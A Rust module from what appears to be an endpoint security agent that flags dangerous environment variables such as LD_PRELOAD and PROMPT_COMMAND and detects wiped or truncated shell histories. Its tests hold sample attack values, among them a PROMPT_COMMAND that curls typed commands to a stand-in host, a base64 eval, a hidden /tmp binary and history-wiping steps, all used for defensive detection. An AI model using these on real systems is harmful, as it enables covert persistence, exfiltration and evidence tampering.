//! What a shell does without starting a program. `export LD_PRELOAD=` shows in the environment
//! of the next program that starts, and `> ~/.bash_history` shows in the file.
use super::linux::Users;
use super::{load, pack, write, Ctx, Writer};
use crate::feed::{cut, Done, Event};
use crate::sys;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap};
use std::hash::{BuildHasher, Hash, RandomState};
use std::io;
use std::os::unix::fs::MetadataExt;
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::Ordering;
use std::time::{Duration, Instant};

/// The kernel gives no program more than this, together with its command.
pub const MOST_ENVIRONMENT: u64 = 6 << 20;
const MOST_VALUES: usize = 10;

/// What tells something in the environment of a program. Nothing else in it is ever kept or
/// sent, because it can hold passwords.
pub fn telling(env: &[u8]) -> Vec<(&'static str, String)> {
    let nothing = |v: &str| v.trim().parse::<i64>() == Ok(0);
    // Many programs use this name for something else, such as ENV=production.
    let is_path = |v: &str| v.starts_with(['/', '~', '.', '$']) && v.contains('/');
    let mut all = Vec::new();
    for v in env.split(|b| *b == 0) {
        let Some(at) = v.iter().take(20).position(|b| *b == b'=') else { continue };
        let value = String::from_utf8_lossy(&v[at + 1..]);
        let some = !value.trim_matches([' ', ':', ';']).is_empty();
        let (name, tells) = match &v[..at] {
            b"LD_PRELOAD" => ("LD_PRELOAD", some),
            b"LD_AUDIT" => ("LD_AUDIT", some),
            b"LD_LIBRARY_PATH" => ("LD_LIBRARY_PATH", some),
            b"BASH_ENV" => ("BASH_ENV", some),
            b"ENV" => ("ENV", is_path(&value)),
            b"PROMPT_COMMAND" => ("PROMPT_COMMAND", some),
            b"HISTFILE" => ("HISTFILE", !some || value.starts_with("/dev/")),
            b"HISTSIZE" => ("HISTSIZE", nothing(&value)),
            b"HISTFILESIZE" => ("HISTFILESIZE", nothing(&value)),
            // Every command matches, so none is kept.
            b"HISTIGNORE" => ("HISTIGNORE", value == "*"),
            _ => continue,
        };
        if tells && all.len() < MOST_VALUES {
            all.push((name, value.into_owned()));
        }
    }
    all
}

/// The files and folders that a value names.
pub fn places(name: &str, value: &str, cwd: &Path) -> Vec<PathBuf> {
    let parts: Vec<&str> = match name {
        // Without a slash it is looked up in the folders of the system.
        "LD_PRELOAD" | "LD_AUDIT" => value.split([' ', ':']).filter(|p| p.contains('/')).collect(),
        "LD_LIBRARY_PATH" => value.split([':', ';']).filter(|p| !p.is_empty()).collect(),
        "BASH_ENV" | "ENV" => vec![value],
        _ => vec![],
    };
    // What follows is filled in by the loader, as in /opt/$LIB/x.so. Only a shell knows ~ and $HOME.
    parts.into_iter().filter(|p| name.starts_with("LD_") || !p.starts_with(['~', '$'])).take(100).map(|p| cwd.join(p.split_once('$').map_or(p, |x| x.0))).collect()
}

/// Folders where anybody may put a file. The agent has a /tmp of its own, so it goes by the name.
const ANYONES: [&str; 5] = ["/tmp", "/var/tmp", "/dev/shm", "/run/shm", "/var/crash"];

/// Who can change one of these files, or put another one in its place: "anyone", "user" for
/// somebody besides root, or "root". Empty when that is not known, as for a container, whose
/// files are elsewhere. Looks at the disk.
pub fn changeable(places: &[PathBuf], container: bool) -> &'static str {
    let plain = |p: &Path| p.components().fold(PathBuf::new(), |mut all, c| {
        if c == Component::ParentDir { all.pop(); } else { all.push(c) }
        all
    });
    let mut worst = if container || places.is_empty() { "" } else { "root" };
    for p in places {
        let p = plain(p);
        let anyones = |p: &Path| ANYONES.iter().any(|a| p.starts_with(a));
        if anyones(&p) {
            return "anyone";
        }
        if container {
            continue;
        }
        // What is not there yet can be put there by whoever may write to the folder. A link or
        // a disk that a user made is not followed: it is theirs, wherever it leads.
        let there = p.ancestors().map(|a| if sys::on_own_disk(a) { sys::resolve(a) } else { Err(io::Error::other("of a user")) })
            .find(|r| !r.as_ref().is_err_and(|e| matches!(e.kind(), io::ErrorKind::NotFound | io::ErrorKind::NotADirectory)));
        match there {
            Some(Ok(t)) if anyones(&t) || t.ancestors().any(|a| std::fs::metadata(a).is_ok_and(|m| m.mode() & 0o002 != 0)) => return "anyone",
            Some(Ok(t)) if sys::out_of_reach(&t) => {}
            _ => worst = "user",
        }
    }
    worst
}

/// Whether the loader and the shell pass over these variables, because the program runs with
/// other rights than its caller, such as sudo.
pub fn is_secure(auxv: &[u8]) -> bool {
    const AT_SECURE: u64 = 23;
    let long = |b: &[u8]| b.try_into().map_or(0, u64::from_ne_bytes);
    // As a program for 32 bits has it.
    let short = |b: &[u8]| b.try_into().map_or(0, u32::from_ne_bytes) as u64;
    let find = |size: usize, number: &dyn Fn(&[u8]) -> u64| auxv.chunks_exact(2 * size).find(|c| number(&c[..size]) == AT_SECURE).map(|c| number(&c[size..]) != 0);
    find(8, &long).or_else(|| find(4, &short)).unwrap_or(false)
}

const DAY: i64 = 86_400_000;
const MOST_TOLD: usize = 20_000;
/// New values of one user within a minute.
const EACH: u32 = 30;

/// What was reported already. Every program inherits the environment of the one before it.
#[derive(Default)]
pub struct Told {
    at: HashMap<u64, i64>,
    key: RandomState,
    minute: i64,
    each: HashMap<String, u32>,
}
impl Told {
    /// Whether this is news. The same is said again after a day.
    pub fn news(&mut self, user: &str, what: impl Hash, now: i64) -> bool {
        let what = self.key.hash_one((user, what));
        if self.at.get(&what).is_some_and(|t| (now - t).abs() < DAY) {
            return false;
        }
        let n = self.each.entry(user.into()).or_default();
        *n += 1;
        if *n > EACH {
            return false;
        }
        if self.at.len() >= MOST_TOLD {
            self.at.retain(|_, t| (now - *t).abs() < DAY);
            if self.at.len() >= MOST_TOLD {
                self.at.clear();
            }
        }
        self.at.insert(what, now);
        true
    }
    /// Says once a minute what was left out.
    pub fn tick(&mut self, now: i64, out: &mut Vec<String>) {
        if (now - self.minute).abs() < 60_000 {
            return;
        }
        self.minute = now;
        for (user, n) in self.each.drain().filter(|(_, n)| *n > EACH) {
            out.push(Event::new("repeated", now).with("User", user).with("LeftOut", true).with("Count", n - EACH)
                .with("message", format!("{} more settings in the environment of programs within a minute were not listed one by one", n - EACH)).line());
        }
    }
}

/// The line for one variable.
pub fn describe(v: Event, name: &str, value: &str, changeable: &str) -> Event {
    v.with("Variable", name).with("Value", if value.is_empty() { "(empty)" } else { cut(value, 1000) }).with("ChangeableBy", changeable)
}

const PICTURE: &str = "history.picture";
const EVERY: Duration = Duration::from_secs(20);
/// An editor or a shell may just be writing the file anew.
const SURE: Duration = Duration::from_millis(if cfg!(test) { 50 } else { 3_000 });
const HISTORIES: [&str; 17] = [
    ".bash_history", ".zsh_history", ".zhistory", ".histfile", ".sh_history", ".ash_history", ".ksh_history", ".history", ".local/share/fish/fish_history",
    ".python_history", ".mysql_history", ".mariadb_history", ".psql_history", ".sqlite_history", ".rediscli_history", ".node_repl_history", ".local/share/powershell/PSReadLine/ConsoleHost_history.txt",
];
/// Most people have some of these. When all are gone, the folder is locked or was cleared away.
const SIGNS_OF_LIFE: [&str; 6] = [".bashrc", ".profile", ".bash_profile", ".cache", ".config", ".ssh"];
const MOST_HOMES: usize = 5_000;
const MOST_READ: u64 = 4 << 20;
/// With fewer lines than the first, nothing is called "much shorter". From the second on it is,
/// too, when nearly nothing is left, even if that is the end.
const ENOUGH: (usize, usize) = (5, 20);

pub fn is_history(p: &Path) -> bool {
    HISTORIES.iter().any(|h| p.ends_with(h))
}

/// What is remembered of a history file. Never its text: a few bits of the checksums of its
/// last commands tell whether they are still there, and not what they were.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
enum Past {
    File { id: (u64, u64), len: u64, changed: i64, touched: i64, lines: usize, last: Vec<u32> },
    Link { to: String, touched: i64 },
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
struct Home {
    id: (u64, u64),
    owner: u32,
    lived_in: bool,
    files: BTreeMap<String, Past>,
}

#[derive(Default, Serialize, Deserialize)]
struct Picture {
    salt: String,
    homes: BTreeMap<PathBuf, Home>,
}

/// The commands in a history, without the times that some shells write beside them.
fn commands(text: &[u8]) -> impl DoubleEndedIterator<Item = &[u8]> {
    text.split(|b| *b == b'\n').map(|l| l.trim_ascii()).filter(|l| !l.is_empty() && !l.starts_with(b"when:") && !(l[0] == b'#' && l[1..].iter().all(u8::is_ascii_digit))).map(|l| {
        // zsh: ": 1700000000:0;ls"
        let command = l.strip_prefix(b": ").and_then(|r| r.iter().position(|b| *b == b';').filter(|i| r[..*i].iter().all(|b| b.is_ascii_digit() || *b == b':')).map(|i| &r[i + 1..]));
        command.unwrap_or(l)
    })
}
fn mark(salt: &str, command: &[u8]) -> u32 {
    let d = Sha256::new().chain_update(salt).chain_update(command).finalize();
    u32::from_le_bytes([d[0], d[1], d[2], d[3]])
}

/// One history file, and whether a last command of `before` is still in it, if it got much shorter.
fn one(p: &Path, before: Option<&Past>, salt: &str) -> io::Result<(Option<Past>, Option<bool>)> {
    let m = sys::meta_at(p, false)?;
    if m.is_link {
        return Ok((Some(Past::Link { to: std::fs::read_link(p)?.to_string_lossy().into_owned(), touched: m.touched }), None));
    }
    // Something else has taken its place.
    if !m.is_file {
        return Ok((None, None));
    }
    let (mut shorter, mut commands_before) = (false, &vec![]);
    if let Some(b @ Past::File { id, len, changed, touched, last, .. }) = before {
        if (*id, *len, *changed, *touched) == (m.id, m.len, m.changed, m.touched) {
            return Ok((Some(b.clone()), None));
        }
        (shorter, commands_before) = (m.len < len / 2, last);
    }
    let f = sys::open_log(p, false)?;
    let (mut text, mut part) = (Vec::new(), vec![0u8; 64 << 10]);
    // The end tells what was typed last.
    let mut at = m.len.saturating_sub(MOST_READ);
    while text.len() < MOST_READ as usize {
        let n = sys::read_at(&f, &mut part, at)?;
        if n == 0 {
            break;
        }
        text.extend_from_slice(&part[..n]);
        at += n as u64;
    }
    let still = shorter.then(|| commands(&text).any(|c| commands_before.contains(&mark(salt, c))));
    let last = commands(&text).rev().take(5).map(|c| mark(salt, c)).collect();
    Ok((Some(Past::File { id: m.id, len: m.len, changed: m.changed, touched: m.touched, lines: commands(&text).count(), last }), still))
}

/// Looks at one home folder. What did not change since `old` is not read again. Of the files
/// that got much shorter it also says whether one of the last commands of before is still there.
fn look(dir: &Path, old: Option<&Home>, salt: &str) -> io::Result<(Home, BTreeMap<String, bool>)> {
    let m = sys::meta_at(dir, true)?;
    let mut home = Home { id: m.id, owner: m.owner.0, lived_in: SIGNS_OF_LIFE.iter().any(|s| sys::meta_at(&dir.join(s), false).is_ok()), files: BTreeMap::new() };
    let mut kept = BTreeMap::new();
    for name in HISTORIES {
        let before = old.and_then(|h| h.files.get(name));
        let now = match one(&dir.join(name), before, salt) {
            Ok((now, still)) => {
                kept.extend(still.map(|s| (name.to_string(), s)));
                now
            }
            Err(e) if matches!(e.kind(), io::ErrorKind::NotFound | io::ErrorKind::NotADirectory) => None,
            // Nobody hides the others behind one that cannot be read.
            Err(_) => before.cloned(),
        };
        home.files.extend(now.map(|n| (name.to_string(), n)));
    }
    Ok((home, kept))
}

#[derive(Clone, Debug, PartialEq)]
struct Finding {
    kind: &'static str,
    name: String,
}

/// What somebody did to these files that does not happen by itself. Shells cut the beginning
/// off a long history, and then the last commands are still there.
fn compare(old: &Home, new: &Home, kept: &BTreeMap<String, bool>) -> Vec<Finding> {
    // Another folder has taken this place, as when an encrypted one is opened or closed.
    if old.id != new.id {
        return vec![];
    }
    let mut all = Vec::new();
    for name in HISTORIES {
        let kind = match (old.files.get(name), new.files.get(name)) {
            (Some(Past::File { lines, .. }), None) if *lines > 0 && (new.lived_in || !old.lived_in) => "history_removed",
            (Some(Past::File { lines, .. }), Some(Past::File { lines: 0, .. })) if *lines > 0 => "history_emptied",
            (Some(Past::File { lines: before, len: long, .. }), Some(Past::File { lines, len, .. }))
                if *before >= ENOUGH.0 && *lines < before / 2 && *len < long / 2 && (kept.get(name) == Some(&false) || (*before >= ENOUGH.1 && *lines <= 10)) => "history_shortened",
            (before, Some(Past::Link { to, .. })) if !matches!(before, Some(Past::Link { to: b, .. }) if b == to) && (to.starts_with("/dev/") || matches!(before, Some(Past::File { lines: 1.., .. }))) => "history_linked",
            _ => continue,
        };
        all.push(Finding { kind, name: name.into() });
    }
    all
}

/// The home folders of people: root's, all below /home, and those that /etc/passwd puts elsewhere.
fn homes() -> Vec<PathBuf> {
    let mut all = vec![PathBuf::from("/root")];
    all.extend(std::fs::read_dir("/home").into_iter().flatten().flatten().map(|e| e.path()).take(MOST_HOMES));
    let text = sys::read_text("/etc/passwd", 64 << 20);
    all.extend(text.lines().filter_map(|l| {
        let f: Vec<&str> = l.split(':').collect();
        let (uid, home) = (f.get(2)?.parse::<u32>().ok()?, Path::new(*f.get(5)?));
        let person = uid == 0 || (1000..65_534).contains(&uid);
        (person && home.is_absolute() && home != Path::new("/") && !home.starts_with("/home")).then(|| home.into())
    }).take(MOST_HOMES));
    all.sort();
    all.dedup();
    all
}

struct Histories<'a> {
    ctx: &'a Ctx,
    picture: Picture,
    first: bool,
    users: Users,
}

impl Histories<'_> {
    /// A folder on another machine may not answer, so each is asked on its own.
    fn ask(&self, dir: &Path) -> io::Result<(Home, BTreeMap<String, bool>)> {
        let (d, old, salt) = (dir.to_path_buf(), self.picture.homes.get(dir).cloned(), self.picture.salt.clone());
        sys::within(super::linux::PATIENCE, &format!("the home folder {}", dir.display()), move || look(&d, old.as_ref(), &salt))
    }

    /// Looks at all of them. False when the agent is stopping.
    fn round(&mut self, homes: &[PathBuf]) -> bool {
        let (mut lines, mut different, mut doubtful) = (Vec::new(), self.first, Vec::new());
        for dir in homes {
            if self.ctx.stop.load(Ordering::Relaxed) {
                return true;
            }
            let began = Instant::now();
            let Ok((new, kept)) = self.ask(dir) else { continue };
            // Whoever fills these files again and again does not keep the processor busy.
            self.ctx.nap(began.elapsed().saturating_sub(Duration::from_millis(5)) * 3);
            let old = self.picture.homes.get(dir);
            // In a folder that is new here, only a link that keeps nothing is worth a word.
            let nobody = Home { id: new.id, ..Default::default() };
            let mut found = if old.is_none() && self.first { vec![] } else { compare(old.unwrap_or(&nobody), &new, &kept) };
            found.retain(|f| !self.ctx.watched.ignored(&dir.join(&f.name)));
            if !found.is_empty() {
                doubtful.push((dir, found));
            } else if old != Some(&new) {
                different = true;
                self.picture.homes.insert(dir.clone(), new);
            }
        }
        if !doubtful.is_empty() {
            self.ctx.nap(SURE);
        }
        for (dir, found) in doubtful {
            let Ok((new, kept)) = self.ask(dir) else { continue };
            let old = self.picture.homes.get(dir).cloned().unwrap_or(Home { id: new.id, ..Default::default() });
            for f in compare(&old, &new, &kept).into_iter().filter(|f| found.contains(f)) {
                lines.push(self.event(dir, &f, &old, &new));
            }
            different = true;
            self.picture.homes.insert(dir.clone(), new);
        }
        let before = self.picture.homes.len();
        self.picture.homes.retain(|d, _| homes.binary_search(d).is_ok());
        if !different && before == self.picture.homes.len() {
            return true;
        }
        self.first = false;
        let Ok(data) = pack(&self.picture) else { return true };
        let (dir, status) = (self.ctx.state_dir.clone(), self.ctx.status.clone());
        let done: Done = Box::new(move || match write(&dir, PICTURE, &data) {
            Ok(()) => status.clear("history"),
            Err(e) => status.set("history", format!("What is known of the history files of shells cannot be saved: {e}")),
        });
        self.ctx.feed.events(lines, Some(done), &self.ctx.stop)
    }

    fn event(&mut self, dir: &Path, f: &Finding, old: &Home, new: &Home) -> String {
        let (path, now) = (dir.join(&f.name), sys::now_ms());
        fn size<'h>(h: &'h Home, name: &str) -> (Option<u64>, Option<usize>, i64, &'h str) {
            match h.files.get(name) {
                Some(Past::File { len, lines, touched, .. }) => (Some(*len), Some(*lines), *touched, ""),
                Some(Past::Link { to, touched }) => (None, None, *touched, cut(to, 1000)),
                None => (None, None, 0, ""),
            }
        }
        let ((len, lines, touched, link), (had, held, ..)) = (size(new, &f.name), size(old, &f.name));
        let who: Option<Writer> = {
            let w = self.ctx.writers.lock().unwrap();
            if touched > 0 { w.of(&path, touched) } else { w.deleted(&path) }
        };
        let mut v = Event::new(f.kind, if touched > 0 && touched <= now { touched } else { now }).with("TargetFilename", path.to_string_lossy()).with("TargetUserName", self.users.name(new.owner))
            .with("LinkTarget", link).with("Size", len).with("PreviousSize", had).with("Lines", lines).with("PreviousLines", held);
        if let Some(w) = who {
            v = v.with("Image", w.image).with("User", w.user).with("ProcessId", w.pid);
        }
        v.line()
    }
}

/// Compares the history files of people with the last look.
pub fn run(ctx: &Ctx) {
    let (picture, damaged) = match load::<Picture>(&ctx.state_dir, PICTURE) {
        Ok(p) => (p, None),
        Err(e) => (None, Some(e)),
    };
    if let Some(e) = damaged {
        ctx.status.set("history", format!("What was known of the history files of shells is damaged ({e:#}). What happened to them while the agent was off cannot be seen"));
    }
    let first = picture.is_none();
    let picture = picture.unwrap_or_else(|| Picture { salt: sys::random_hex().unwrap_or_default(), homes: BTreeMap::new() });
    let mut h = Histories { ctx, picture, first, users: Users::default() };
    while !ctx.stop.load(Ordering::Relaxed) {
        // Without an answer everything stays as it is.
        if sys::within(super::linux::PATIENCE, "the list of home folders", || Ok(homes())).is_ok_and(|all| !h.round(&all)) {
            return;
        }
        ctx.nap(EVERY);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::{Config, Monitor};
    use crate::feed::{Feed, Item};
    use serde_json::Value;
    use std::fs;
    use std::os::unix::fs::{symlink, PermissionsExt};
    use std::sync::mpsc::Receiver;

    #[test]
    fn only_variables_that_tell_something_are_looked_at() {
        let env = b"PATH=/usr/bin\0AWS_SECRET_ACCESS_KEY=abc\0LD_PRELOAD=/tmp/x.so\0ENV=production\0HISTSIZE=1000\0HISTFILESIZE=0\0HISTFILE=\0LD_AUDIT=\0junk\0=x\0PROMPT_COMMAND=history -a\0MY_LD_PRELOAD=/a\0ENV=$HOME/.shrc\0";
        let all: Vec<String> = telling(env).into_iter().map(|(n, v)| format!("{n}={v}")).collect();
        assert_eq!(all, ["LD_PRELOAD=/tmp/x.so", "HISTFILESIZE=0", "HISTFILE=", "PROMPT_COMMAND=history -a", "ENV=$HOME/.shrc"]);
        assert!(telling(b"HISTFILE=/home/ann/.bash_history\0HISTIGNORE=ls:cd\0HISTSIZE=\0LD_LIBRARY_PATH=:\0").is_empty());
        assert_eq!(telling(&b"HISTFILE=/dev/null\0".repeat(1000)).len(), MOST_VALUES);
        // With sudo and the like the loader does not listen to any of this.
        let (long, short) = (|a: u64, b: u64| [a.to_ne_bytes(), b.to_ne_bytes()].concat(), |a: u32, b: u32| [a.to_ne_bytes(), b.to_ne_bytes()].concat());
        let rows = |on: u64| [long(6, 4096), long(23, on), long(0, 0)].concat();
        assert!(is_secure(&rows(1)) && !is_secure(&rows(0)) && !is_secure(b""));
        assert!(is_secure(&[short(6, 4096), short(23, 1), short(0, 0)].concat()));
        assert!(!is_secure(&fs::read("/proc/self/auxv").unwrap()));
    }

    #[test]
    fn who_can_change_a_library_is_told() {
        let t = tempfile::tempdir_in(std::env::current_exe().unwrap().parent().unwrap()).unwrap();
        let mine = fs::canonicalize(t.path()).unwrap();
        if changeable(std::slice::from_ref(&mine), false) == "anyone" {
            return eprintln!("skipped, because this program lies in a folder where anybody can write");
        }
        let of = |name: &str, value: &str, container| changeable(&places(name, value, &mine), container);
        assert_eq!(of("LD_PRELOAD", "/tmp/x.so", false), "anyone");
        assert_eq!(of("LD_PRELOAD", "/usr/lib/../../tmp/x.so", true), "anyone");
        assert_eq!(of("LD_PRELOAD", "libjemalloc.so.2", false), "");
        assert_eq!(of("LD_PRELOAD", "/opt/x.so", true), "");
        // The folder of this test belongs to whoever runs it, which may be root.
        if fs::metadata(&mine).unwrap().uid() != 0 {
            assert_eq!(of("LD_PRELOAD", "libc.so.6:./x.so", false), "user");
            assert_eq!(of("BASH_ENV", &format!("{}/later/x", mine.display()), false), "user");
            symlink("/etc/passwd", mine.join("link")).unwrap();
            assert_eq!(of("BASH_ENV", &format!("{}/link", mine.display()), false), "user");
        }
        if sys::out_of_reach(Path::new("/usr/bin")) {
            assert_eq!(of("LD_PRELOAD", "/usr/bin/none.so /usr/bin/$LIB/x.so", false), "root");
        }
        assert_eq!(of("ENV", "$HOME/.shrc", false), "");
        fs::create_dir(mine.join("open")).unwrap();
        fs::set_permissions(mine.join("open"), PermissionsExt::from_mode(0o1777)).unwrap();
        assert_eq!(of("LD_LIBRARY_PATH", &format!("/usr/lib:{}/open/lib", mine.display()), false), "anyone");
    }

    #[test]
    fn the_same_is_said_once_and_nobody_can_say_too_much() {
        let (mut t, mut out) = (Told::default(), vec![]);
        t.tick(DAY, &mut out);
        assert!(t.news("ann", 1, DAY) && !t.news("ann", 1, DAY + 5) && t.news("bob", 1, DAY) && t.news("ann", 1, 2 * DAY));
        assert_eq!((0..1000).filter(|i| t.news("ann", (7, i), DAY)).count(), EACH as usize - 2);
        assert!(t.news("bob", 2, DAY));
        t.tick(DAY + 60_000, &mut out);
        assert!(out.len() == 1 && out[0].contains("972 more settings"), "{out:?}");
        assert!(t.news("ann", (7, 999), DAY + 60_000));
    }

    fn said(rx: &Receiver<Item>) -> Vec<Value> {
        rx.try_iter().flat_map(|i| {
            if let Some(d) = i.done {
                d();
            }
            i.lines
        }).map(|l| serde_json::from_str(&l).unwrap()).collect()
    }

    #[test]
    fn a_history_that_was_wiped_is_told_from_one_that_a_shell_cut() {
        let t = tempfile::tempdir().unwrap();
        let (state, ann, bob) = (t.path().join("state"), t.path().join("ann"), t.path().join("bob"));
        [&state, &ann, &bob].iter().for_each(|d| fs::create_dir(d).unwrap());
        let cfg = Config { state_dir: state.clone(), monitor: Monitor { integrity: true, ignore: vec!["**/.psql_history".into()], ..Default::default() }, ..Default::default() };
        let (feed, rx) = Feed::new(100);
        let ctx = Ctx::new(&cfg, feed, Default::default(), Default::default());
        let homes = [ann.clone(), bob.clone()];
        let start = |first| Histories { ctx: &ctx, picture: load(&state, PICTURE).unwrap().unwrap_or(Picture { salt: "s".into(), ..Default::default() }), first, users: Users::default() };
        let put = |from: usize, to: usize| fs::write(ann.join(".bash_history"), (from..to).map(|i| format!("#17000{i}\nsecret {i}\n")).collect::<String>()).unwrap();
        let mut h = start(true);
        // What was so before the agent came is not news.
        symlink("/dev/null", bob.join(".mysql_history")).unwrap();
        fs::write(ann.join(".bashrc"), "").unwrap();
        fs::write(ann.join(".zsh_history"), ": 1700000000:0;ls\n").unwrap();
        put(0, 1000);
        let round = |h: &mut Histories| {
            assert!(h.round(&homes));
            said(&rx).iter().map(|v| format!("{} {}", v["nabasiem_event"].as_str().unwrap(), Path::new(v["TargetFilename"].as_str().unwrap()).file_name().unwrap().to_string_lossy())).collect::<Vec<_>>()
        };
        assert!(round(&mut h).is_empty());
        // More was typed, and then the shell kept only the last lines.
        for (from, to) in [(0, 1100), (700, 1200), (1150, 1210), (1195, 1230)] {
            put(from, to);
            assert_eq!(round(&mut h), Vec::<String>::new(), "{from} {to}");
        }
        assert!(!format!("{:?}", h.picture.homes).contains("secret") && !zstd::decode_all(&fs::read(state.join(PICTURE)).unwrap()[..]).unwrap().windows(6).any(|w| w == b"secret"));

        // The beginning is left, and what was typed last is gone.
        put(0, 1000);
        round(&mut h);
        put(0, 100);
        assert_eq!(round(&mut h), ["history_shortened .bash_history"]);
        assert!(round(&mut h).is_empty());
        // The agent is off meanwhile.
        fs::write(ann.join(".bash_history"), "\n").unwrap();
        let mut h = start(false);
        assert_eq!(round(&mut h), ["history_emptied .bash_history"]);
        put(0, 5);
        assert!(round(&mut h).is_empty());
        fs::remove_file(ann.join(".bash_history")).unwrap();
        fs::remove_file(ann.join(".zsh_history")).unwrap();
        symlink("/dev/null", ann.join(".zsh_history")).unwrap();
        symlink("/srv/dotfiles/x", ann.join(".python_history")).unwrap();
        symlink("/dev/null", ann.join(".psql_history")).unwrap();
        assert_eq!(round(&mut h), ["history_removed .bash_history", "history_linked .zsh_history"]);
        assert!(round(&mut h).is_empty());

        // What `history -c; history -w` leaves.
        put(0, 12);
        round(&mut h);
        fs::write(ann.join(".bash_history"), "history -w\n").unwrap();
        assert_eq!(round(&mut h), ["history_shortened .bash_history"]);

        // What cannot be read hides nothing else.
        put(0, 5);
        round(&mut h);
        fs::create_dir(ann.join(".local")).unwrap();
        fs::set_permissions(ann.join(".local"), PermissionsExt::from_mode(0o0)).unwrap();
        fs::write(ann.join(".bash_history"), "").unwrap();
        assert_eq!(round(&mut h), ["history_emptied .bash_history"]);
        fs::set_permissions(ann.join(".local"), PermissionsExt::from_mode(0o755)).unwrap();

        // A closed folder has lost everything, and that is not what this is about.
        put(0, 5);
        round(&mut h);
        fs::remove_file(ann.join(".bashrc")).unwrap();
        fs::remove_file(ann.join(".bash_history")).unwrap();
        assert!(round(&mut h).is_empty());
        // Somebody else has this name now.
        fs::write(bob.join(".bash_history"), "ls\n").unwrap();
        round(&mut h);
        fs::rename(&bob, t.path().join("old")).unwrap();
        fs::create_dir(&bob).unwrap();
        assert!(round(&mut h).is_empty());
    }

    #[test]
    fn a_wiped_history_names_the_program_that_did_it() {
        let t = tempfile::tempdir().unwrap();
        let ann = t.path().join("ann");
        fs::create_dir(&ann).unwrap();
        let p = ann.join(".bash_history");
        fs::write(&p, "ls\n").unwrap();
        let (feed, rx) = Feed::new(100);
        let ctx = Ctx::new(&Config { state_dir: t.path().into(), ..Default::default() }, feed, Default::default(), Default::default());
        let mut h = Histories { ctx: &ctx, picture: Picture::default(), first: true, users: Users::default() };
        h.round(std::slice::from_ref(&ann));
        said(&rx);
        fs::write(&p, "").unwrap();
        ctx.writers.lock().unwrap().keep(&p, Writer { image: "/usr/bin/bash".into(), user: "ann".into(), pid: 7, at: sys::now_ms(), deleted: false, update: false });
        assert!(!ctx.writers.lock().unwrap().news);
        h.round(std::slice::from_ref(&ann));
        let v = &said(&rx)[0];
        assert!(v["Image"] == "/usr/bin/bash" && v["User"] == "ann" && v["Size"] == 0 && v["PreviousSize"] == 3 && v["PreviousLines"] == 1 && v["TargetUserName"].is_string(), "{v}");
        assert!(is_history(&p) && is_history(Path::new("/root/.local/share/fish/fish_history")) && !is_history(Path::new("/root/bash_history")));
    }

    #[test]
    fn the_rules_fire_on_what_somebody_hides_and_on_nothing_ordinary() {
        let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("..");
        let parsers = nabasiem::parse::Parsers::load(&root.join("parsers")).unwrap();
        let mut rules = nabasiem::detect::Detector::load(&root.join("rules")).unwrap();
        assert!(rules.skipped.is_empty(), "{:?}", rules.skipped);
        let mut hits = |v: Event| {
            let mut e = parsers.parse("t", "1".into(), sys::now_ms(), &nabasiem::parse::wrap("web01", crate::batch::SELF, 0, &v.line()));
            assert!(e.activity.is_some() && e.source == "nabasiem-endpoint", "{}", e.raw);
            rules.process(&mut e).iter().map(|h| h.rule_id[h.rule_id.len() - 4..].to_string()).collect::<Vec<_>>().join(" ")
        };
        for (user, name, value, by, want) in [
            ("ann", "LD_PRELOAD", "/tmp/x.so", "anyone", "2030"), ("root", "LD_AUDIT", "/home/ann/x.so", "user", "2030"), ("root", "LD_PRELOAD", "/tmp/.mount_a/x.so", "anyone", "2030"),
            ("ann", "LD_PRELOAD", "/tmp/.mount_a/x.so /tmp/y.so", "anyone", "2030"), ("ann", "LD_PRELOAD", "/tmp/.mount_CurABC/usr/lib/x.so", "anyone", ""),
            ("ann", "LD_PRELOAD", "/home/ann/.steam/overlay.so", "user", ""), ("root", "LD_PRELOAD", "/usr/lib/libjemalloc.so.2", "root", ""), ("0", "LD_PRELOAD", "libeatmydata.so", "", ""),
            ("root", "LD_LIBRARY_PATH", "/tmp/lib:/usr/lib", "anyone", "2031"), ("root", "LD_LIBRARY_PATH", "/tmp/_MEIx1:/usr/lib", "anyone", ""), ("ann", "LD_LIBRARY_PATH", "/tmp/build/.libs", "anyone", ""),
            ("ann", "BASH_ENV", "/dev/shm/e", "anyone", "2032"), ("root", "ENV", "/home/ann/e", "user", "2032"), ("ann", "BASH_ENV", "/usr/share/modules/init/bash", "root", ""), ("ann", "BASH_ENV", "/home/ann/.bash_env", "user", ""),
            ("ann", "PROMPT_COMMAND", "history -a; curl -s http://192.0.2.1/$(history 1)", "", "2033"), ("ann", "PROMPT_COMMAND", "(/tmp/.x &)", "", "2033"), ("ann", "PROMPT_COMMAND", "eval \"$(echo aWQ= | base64 -d)\"", "", "2033"),
            ("ann", "PROMPT_COMMAND", "history -a; history -c; history -r; __vte_prompt_command; date > /tmp/last", "", ""), ("ann", "PROMPT_COMMAND", "printf '\\033]0;%s@%s' \"$USER\" \"$HOSTNAME\"", "", ""),
            ("ann", "HISTFILE", "", "", "2034"), ("root", "HISTSIZE", "0", "", "2034"),
        ] {
            assert_eq!(hits(describe(Event::new("environment", 0).with("Image", "/usr/bin/ls").with("User", user), name, value, by)), want, "{user} {name}={value} {by}");
        }
        for (kind, file, to, want) in [
            ("history_emptied", "/root/.bash_history", "", "2035"), ("history_shortened", "/home/ann/.zsh_history", "", "2035"), ("history_removed", "/home/ann/.local/share/fish/fish_history", "", "2035"),
            ("history_removed", "/home/ann/.python_history", "", "2037"), ("history_linked", "/home/ann/.bash_history", "/dev/null", "2036"), ("history_linked", "/home/ann/.mysql_history", "/dev/null", "2037"),
            ("history_linked", "/home/ann/.bash_history", "/home/ann/dotfiles/history", ""),
        ] {
            assert_eq!(hits(Event::new(kind, 0).with("TargetFilename", file).with("TargetUserName", "ann").with("LinkTarget", to)), want, "{kind} {file}");
        }
    }
}
